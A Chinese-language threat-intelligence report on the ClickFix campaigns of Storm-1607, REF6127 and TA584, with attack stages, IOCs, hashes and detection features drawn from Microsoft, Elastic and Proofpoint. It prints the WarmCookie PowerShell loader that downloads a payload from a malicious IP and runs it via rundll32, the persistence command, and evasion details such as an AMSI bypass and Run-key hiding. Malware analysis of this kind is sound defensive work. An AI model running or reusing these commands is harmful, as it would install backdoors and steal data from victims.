# [事件] Storm-1607 仿冒 Word 文档报错弹窗诱导执行命令投递后门

* **攻击类型**：ClickFix 命令诱导（仿冒 Word 文档扩展缺失/渲染报错弹窗、假人机验证 CAPTCHA）投递商业加载器与定制后门
* **活跃时间与地区**：2024 年 3 月–2025 年 12 月（微软于 2024 年 3–6 月首次观测到 Storm-1607 使用 ClickFix，其中 2024 年 5 月单波即发送**数万封**钓鱼邮件；Elastic 于 2024 年 4 月下旬追踪 REF6127 每日投递 WarmCookie；Proofpoint 追踪重叠集群 TA584 / Storm-0900 于 2025 年 7 月下旬起全面转向 ClickFix，单波邮件量达**数千至近 20 万封**，2025 年 3–12 月月均活动量增长 3 倍）· 美国、加拿大（Storm-1607），以及北美、英国、爱尔兰、德国、澳大利亚等多国数百家组织（REF6127 / TA584，规避 CIS 国家语言）
* **涉事软件与样本**：
  * **威胁集群**：`Storm-1607`（ClickFix 早期首创集群）、`REF6127`、`TA584`（与 `Storm-0900` 重叠）
  * **伪装载体与诱饵主题**：仿冒 Microsoft Word 新建文档/Word Online 扩展缺失报错页面（附件如 `reports_528647.html`）、付款与发票通知、招聘企业面试邀请（主题 `"We’re Interested"`，如仿冒 Michael Page、Adecco）、医疗与政府机构（OSHA、Medicare、HSE、Companies House、BBB 投诉、PayPal、OneDrive）及包裹实物照片诱饵
  * **投递载荷与后门家族**：`DarkGate`（Storm-1607 投递）、`WARMCOOKIE`（Windows DLL 后门 `RtlUpd.dll`，REF6127 与 TA584 2024 年投递）、`XWorm "P0WER"`（TA584 2024 下半年至今主力）、`Tsundere Bot`（TA584 2025 年 11–12 月新增 Node.js MaaS 后门，含面板 `"Tsundere Netto"` / `"Tsundere Reborn"`）
  * **相关域名、URL 与 C2**：
    * **WarmCookie / REF6127**：钓鱼跳转域 `omeindia[.]com`、落地页域 `assets.work-for[.]top`、落地页 IP `45.9.74[.]135`、载荷托管 `http://80.66.88[.]146/data/5fb6dd81093a0d6812c17b12f139ce35`、C2 IP `185.49.69[.]41`
    * **TA584**：`94.159.113.37`（AS216234 Komskov Vadim Aleksandrovich，ClickFix 载荷 URL `hxxp://94.159.113.37/ssd[.}png`）、`85.236.25.119`（Tsundere Bot C2）、`193.17.183.126:3001`（Tsundere Bot EtherHiding 解析 C2）、`80.64.19.148` / `85.208.84.208` / `178.16.52.242` / `94.159.113.64`（XWorm C2）
  * **已知样本与文件特征（SHA-256）**：
    * `ccde1ded028948f5cd3277d2d4af6b22fa33f53abde84ea2aa01f1872fad1d13`（`RtlUpd.dll` / WARMCOOKIE，安装路径 `C:\ProgramData\RtlUpd\RtlUpd.dll`，计划任务名 `RtlUpd`）
    * `bbedc389af45853493c95011d9857f47241a36f7f159305b097089866502ac99`（TA584 投递 XWorm 的远程 PowerShell 脚本，2025-12）
    * `441c49b6338ba25519fc2cf1f5cb31ba51b0ab919c463671ab5c7f34c5ce2d30`（XWorm SharpHide 载荷，2025-12）
    * 早期 JS 样本名示例：`Update_23_04_2024_5689382.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：商务发票 HTML 附件与定制定向主题邮件投递

* **行为序列与强迫交互**：
  1. **Storm-1607（2024 年 3–6 月，ClickFix 首现活动）**：攻击者向美国与加拿大企业大规模发送以付款（payment）与发票（invoice）为主题的钓鱼邮件（2024 年 5 月单波达数万封），随信附带恶意 HTML 附件（如 `reports_528647.html`）。
  2. **REF6127 / WarmCookie（2024 年 4 月下旬起）**：攻击者以招聘公司名义发送高定制化邮件，直呼收件人姓名及其当前任职公司名称，以新职位机会诱导受害者点击内嵌链接（经被入侵站点如 `omeindia[.]com` 跳转至 `45.9.74[.]135` / `assets.work-for[.]top`）查看所谓内部系统的职位描述文档。
  3. **TA584 / Storm-0900 演进线（2025 年 7 月下旬起）**：利用被入侵个人邮箱、SendGrid 或 Amazon SES 发送含受害者专属唯一链接的钓鱼邮件（主题覆盖医疗结果、税务、BBB 投诉、HSE 健康安全通知、甚至印有受害者姓名住址的「实物快递包裹照片」），经 `404 TDS`（返回 HTTP 404 状态码后利用 `meta refresh` 自动跳转，链接有效期通常约 1 天）、AWS S3 或 `Keitaro TDS` 结合地理围栏（Geofencing）与 IP 过滤后送达定制落地页。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼邮件主题（REF6127 招聘诱饵原话）】**
> * `"We’re Interested"`（我们很感兴趣）
>
> **【原文转述话术】**
> * **Storm-1607 发票附件诱导（Microsoft 报告转述）**：钓鱼邮件采用付款与发票通知话术，诱导收件人打开名为 `reports_528647.html` 等财务报表样式的 HTML 附件。
> * **TA584 紧迫感页面设计（Proofpoint 报告转述）**：邮件与落地页品牌保持一致，并在页面右上角固定展示倒计时器及网址参数带入的受害者姓名，迫使目标误以为必须在有限时间内回复或处理重要通知。

#### 阶段 2：仿冒 Word 文档报错弹窗与 ClickFix 剪贴板投毒

* **行为序列与强迫交互**：
  1. **Storm-1607 假 Word 报错弹窗**：受害者本地双击打开 `reports_528647.html` 后，浏览器加载出高度仿冒 Microsoft Word 新建文档的背景画面，并在前端弹出一个错误提示对话框（早期变体常仿冒 Word Online 扩展缺失或类似 Chrome `"Aw, Snap!"` 崩溃报错），引导用户点击对话框中的 `"How to fix"`（如何修复）按钮。
  2. 当受害者点击 `"How to fix"` 按钮时，页面 JavaScript 在后台静默将恶意命令写入操作系统剪贴板（通过 Clipboard API `navigator.clipboard.writeText()` 或传统 `document.execCommand()`），同时对话框界面动态展开「修复步骤说明」。
  3. **REF6127 与 TA584 验证码分支**：REF6127 落地页要求用户先通过 CAPTCHA 挑战才允许下载文档；TA584 自 2025 年 7 月下旬起在「滑动（Slide）」CAPTCHA 通过后直接切入 ClickFix 操作引导页，且服务端限定仅允许访问过该落地页的同一 IP 地址拉取后续脚本，在回调确认载荷被访问后自动将浏览器跳转至无害官网（如 `docusign.com`）。
* **真实诱骗原话 / 界面文案**：

> **【假 Word 报错弹窗按钮文案（Storm-1607）】**
> * `"How to fix"`（如何修复）
>
> **【原文转述话术】**
> * **假 Word 文档报错交互（Microsoft 报告转述）**：HTML 页面加载伪造的 Microsoft Word 新建文档背景图及报错对话框，告知用户出现文档/扩展异常并提示点击 `"How to fix"` 按钮；点击后对话框随即展示新指引，教导用户如何打开 Windows Terminal 并将已复制的内容粘贴执行。

#### 阶段 3：诱导手动运行系统脚本宿主执行落地加载器

* **行为序列与强迫交互**：
  1. **Storm-1607 手工粘贴执行**：按照假报错对话框展开的分步操作指南，受害者自行打开 Windows Terminal、PowerShell 或 `Win + R` 运行对话框（该操作会在注册表 `RunMRU` 中留痕），将剪贴板中的恶意指令粘贴并回车运行，从而绕过邮件网关与浏览器下载保护，直接投递 `DarkGate` 商业加载器（具备键盘记录、加密货币挖矿、C2 通信与二次载荷下载能力）。
  2. **REF6127 脚本下载与 BITS 拉取 WarmCookie**：通过 CAPTCHA 验证后页面下载混淆 JavaScript（如 `Update_23_04_2024_5689382.js`），运行后调用 PowerShell 借助后台智能传输服务（BITS `Start-BitsTransfer`）从 `http://80.66.88[.]146/data/5fb6dd81093a0d6812c17b12f139ce35` 拉取临时文件至 `%TEMP%` 随机命名文件（如 `wid4ta3v.3gm`），并调用 `rundll32.exe <文件路径>,Start` 执行导出函数 `Start`。
  3. **TA584 ClickFix 远程脚本加载**：受害者完成 ClickFix 操作触发 PowerShell 后，脚本请求同 IP 鉴权的远程中间 PowerShell 脚本（如 `hxxp://94.159.113.37/ssd[.}png`），分支投递 `XWorm "P0WER"`（通过反射强制设置 `amsiInitFailed` 绕过 AMSI，并在 `RegSvcs[.]exe` 进程中执行进程镂空注入，随后主动清空剪贴板擦除 ClickFix 命令痕迹）或 `Tsundere Bot`（直接从 `nodejs.org` 安装官方 Node.js 运行时并解密两段 AES 加密 JS 脚本）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体粘贴引导逐字文案（报告确认界面指示用户打开 Windows Terminal / PowerShell 或 `Win + R` 粘贴已复制命令）。

#### 阶段 4：计划任务/空字节隐藏持久化与后门全权控制

* **行为序列与强迫交互**：
  1. **WarmCookie 持久化与系统权限提权**：`Start` 导出函数将自身从临时目录复制至 `C:\ProgramData\RtlUpd\RtlUpd.dll`，并通过 Windows 任务计划程序 COM 接口创建名为 `RtlUpd` 的计划任务，设定每天每隔 **10 分钟**以系统权限（System）自动执行 `"C:\WINDOWS\system32\rundll32.exe" "C:\ProgramData\RtlUpd\RtlUpd.dll",Start /p`。
  2. **WarmCookie 沙箱检测与 C2 后门控制**：带 `/p` 参数进入第二阶段后，校验 CPU 核心数与 `GlobalMemoryStatusEx` 内存阈值（如处理器 `>= 4` 且内存值 `>= 0xF00`，或处理器 `>= 8`，或内存 `> 0x2000`），创建互斥体并采集卷序列号、DNS 域、计算机名与用户名，经 RC4（密钥 `24de21a8dc08434c`）与 Base64 加密后封装在 HTTP `Cookie` 字段中以旧版 IE User-Agent 向 `185.49.69[.]41` 回传；C2 下发 7 类指令号（`1` 采集 IP 与 CPU、`2` 利用 `GDI32/GDIPLUS BitBlt` 截屏、`3` 枚举 `Uninstall` 注册表已装软件、`4` 无窗口执行 `cmd.exe /c`、`5` 写文件、`6` 读文件、`10` 删除 `RtlUpd` 计划任务）。
  3. **TA584 隐蔽持久化与区块链 C2**：`XWorm` 下载并运行 `SharpHide` 插件，在注册表 `Run` 键名中插入空字节 `\x00`（令 `Regedit.exe` 等标准工具因视作字符串结束符而无法枚举显示），每次开机触发 `mshta` 执行 VBScript 单行代码以 `WindowStyle=0` 隐蔽运行 PowerShell 从外部 IP 动态拉取载荷；`Tsundere Bot` 则检测并避开 CIS 地区语言，借助以太坊公共 RPC 节点通过智能合约与钱包（EtherHiding 变体）共识解析出 C2 地址（如 `193.17.183.126:3001`）并维持 WebSocket `ping/pong` 心跳，等待下发任意 JS 或横向移动/勒索软件前置载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为后门持久化、屏幕窃取、命令行控制与数据回传阶段）。

---

### 真实样本静态逆向与代码对抗特征

1. **WarmCookie PowerShell BITS 下载加载指令（Elastic Security Labs 披露）**：
   ```powershell
   start-job { param($a) Import-Module BitsTransfer; $d = $env:temp + '\' +
       [System.IO.Path]::GetRandomFileName(); Start-BitsTransfer -Source
       'http://80.66.88[.]146/data/5fb6dd81093a0d6812c17b12f139ce35'
       -Destination $d; if (![System.IO.File]::Exists($d)) {exit}; $p = $d +
       ',Start'; rundll32.exe $p; Start-Sleep -Seconds 10} -Argument 0 | wait-job | Receive-Job
   ```
   * **计划任务持久化命令行**：
   ```bat
   "C:\WINDOWS\system32\rundll32.exe" "C:\ProgramData\RtlUpd\RtlUpd.dll",Start /p
   ```

2. **WarmCookie 字符串加密、动态 API 与通信校验结构（Elastic Security Labs 披露）**：
   * `.rdata` 节中加密字符串结构为「4 字节长度 + 4 字节 RC4 密钥 + 密文」，解密后使用完毕立即从内存擦除以规避内存特征扫描；动态加载 DLL（无 API 哈希）。
   * **变种种子 CRC32 校验与自定义通信结构体**（C2 校验与首包 HTTP Cookie 载荷，`User-Agent: Mozilla / 4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1;.NET CLR 1.0.3705`）：
   ```c
   enum request_type
   {
       REGISTRATION = 1,
       COMMAND = 2
   };

   struct os_info
   {
       int major_version;
       int minor_version;
       int build_number;
       int version_calc;
   };

   struct initial_request
   {
       int checksum_c2_message_data;
       int checksum_volume_mutex;
       int checksum_computer_name_username;
       request_type request_type;
       os_info os_ver;
       int offset_to_dns_domain;
       int size_base64_dns_domain;
       int offset_to_base64_computer_name;
       int size_base64_computer_name;
       int offset_to_base64_username;
       int size_base64_username;
       char base64_dns_domain[];
       char base64_username[];
       char base64_computer_name[];
   };
   ```
   * **三项回传校验值计算公式**：`CRC32(c2_message_data)`、`CRC32(mutex) ^ volume serial number`、`CRC32(username) ^ CRC32(computer name)`，样本互斥体示例：`f92e6f3c-9cc3-4be0-966c-1be421e69140`、`91f785f4-2fa4-4c85-954d-b96768ca76f2`。

3. **ClickFix 终端检测特征（Microsoft 披露 `RunMRU` 猎捕逻辑）**：
   * `Win + R` 对话框由 `explorer.exe` 加载 `tiptsf.dll` 模块并受 `MAX_PATH`（实际最大 259 字符 + `\0`）限制，成功执行后写入注册表 `\CurrentVersion\Explorer\RunMRU`。
   * 常见载荷特征包含 `powershell`（`iwr`/`irm`/`iex`）、`mshta`、`rundll32`、`wscript`、`curl`、`wget`，并将脚本伪装为 `.png`、`.mp3`、`.mp4`、`.wav`、`.jpg` 等媒体扩展名或双扩展名（如 `file.hta.mp4`），同时常在命令行末尾附加伪装确认注释（如 `✅ “I am not a robot – reCAPTCHA Verification ID: XXXX”`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Think before you Click(Fix): Analyzing the ClickFix social engineering technique - Microsoft](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique)
  * [Dipping into Danger: The WARMCOOKIE backdoor - Elastic Security Labs](https://www.elastic.co/security-labs/threat-command/dipping-into-danger)
  * [TA584 Innovates Initial Access with ClickFix and WarmCookie History - Proofpoint](https://www.proofpoint.com/jp/blog/threat-insight/cant-stop-wont-stop-ta584-innovates-initial-access)
